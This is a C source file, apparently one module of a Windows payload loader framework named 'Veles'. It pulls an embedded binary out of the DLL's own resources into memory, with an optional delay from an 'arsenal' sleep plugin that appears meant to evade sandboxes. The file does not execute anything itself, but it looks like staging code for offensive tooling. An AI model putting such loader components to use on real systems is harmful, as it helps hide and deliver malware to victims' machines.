#include "Windows.h"
#include "plugin_selection.h"
#ifndef VELES_PLUGIN_ARSENAL_SLEEP
#define VELES_PLUGIN_ARSENAL_SLEEP 0
#endif
#if VELES_PLUGIN_ARSENAL_SLEEP
#include "arsenal/sleep.h"
#endif
#include "lib/cstdlib.h"
#include "loader_types.h"
#include "delivery/resource.h"
#include "instance.h"
#include "lib/log.h"
#include "lib/hooks.h"

extern IMAGE_DOS_HEADER __ImageBase;

Result fetch_impl(IN PInstance inst, OUT PBYTE *binary, OUT SIZE_T *bin_len) {
    HRSRC hRsrc = NULL;
    HGLOBAL hGlobal = NULL;
    PBYTE pData = NULL;
    DWORD dwSize = 0;
    PBYTE buffer = NULL;
    DWORD resource_id = 0;

    if (!inst || !binary || !bin_len) {
        return RESULT_APP("invalid resource delivery parameters");
    }
    *binary = NULL;
    *bin_len = 0;

#if VELES_PLUGIN_ARSENAL_SLEEP
    xSleep(30);
#endif

    Result result = instance_get_exact(inst, DELIVERY_RESOURCE_ID_KEY, &resource_id, sizeof(resource_id));
    if (RESULT_FAILED(result)) return result;

    HMODULE hModule = (HMODULE)&__ImageBase;

    DINFO("thisDLL: %p | rsrc_id: %lu", (void *)hModule, resource_id);

    hRsrc = FindResourceA(hModule, MAKEINTRESOURCEA(resource_id), RT_RCDATA);
    if (!hRsrc) {
        return RESULT_WINAPI("FindResourceA");
    }

    dwSize = SizeofResource(hModule, hRsrc);
    if (!dwSize) {
        return RESULT_WINAPI("SizeofResource");
    }

    hGlobal = LoadResource(hModule, hRsrc);
    if (!hGlobal) {
        return RESULT_WINAPI("LoadResource");
    }

    pData = (PBYTE)LockResource(hGlobal);
    if (!pData) {
        return RESULT_WINAPI("LockResource");
    }

    buffer = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwSize);
    if (!buffer) {
        return RESULT_APP("failed to allocate resource buffer");
    }

    for (DWORD i = 0; i < dwSize; i++) buffer[i] = pData[i];

    *binary = buffer;
    *bin_len = dwSize;

    DSUCC("Loaded %lu bytes from embedded resource", dwSize);
    DINFO("First bytes: %x %x", (*binary)[0], (*binary)[1]);

    return RESULT_OK;
}

void delivery_cleanup(IN PInstance inst, IN PBYTE binary, IN SIZE_T bin_len) {
    mem_set(binary, '\0', bin_len);
    if (binary) HeapFree(GetProcessHeap(), 0, binary);
}
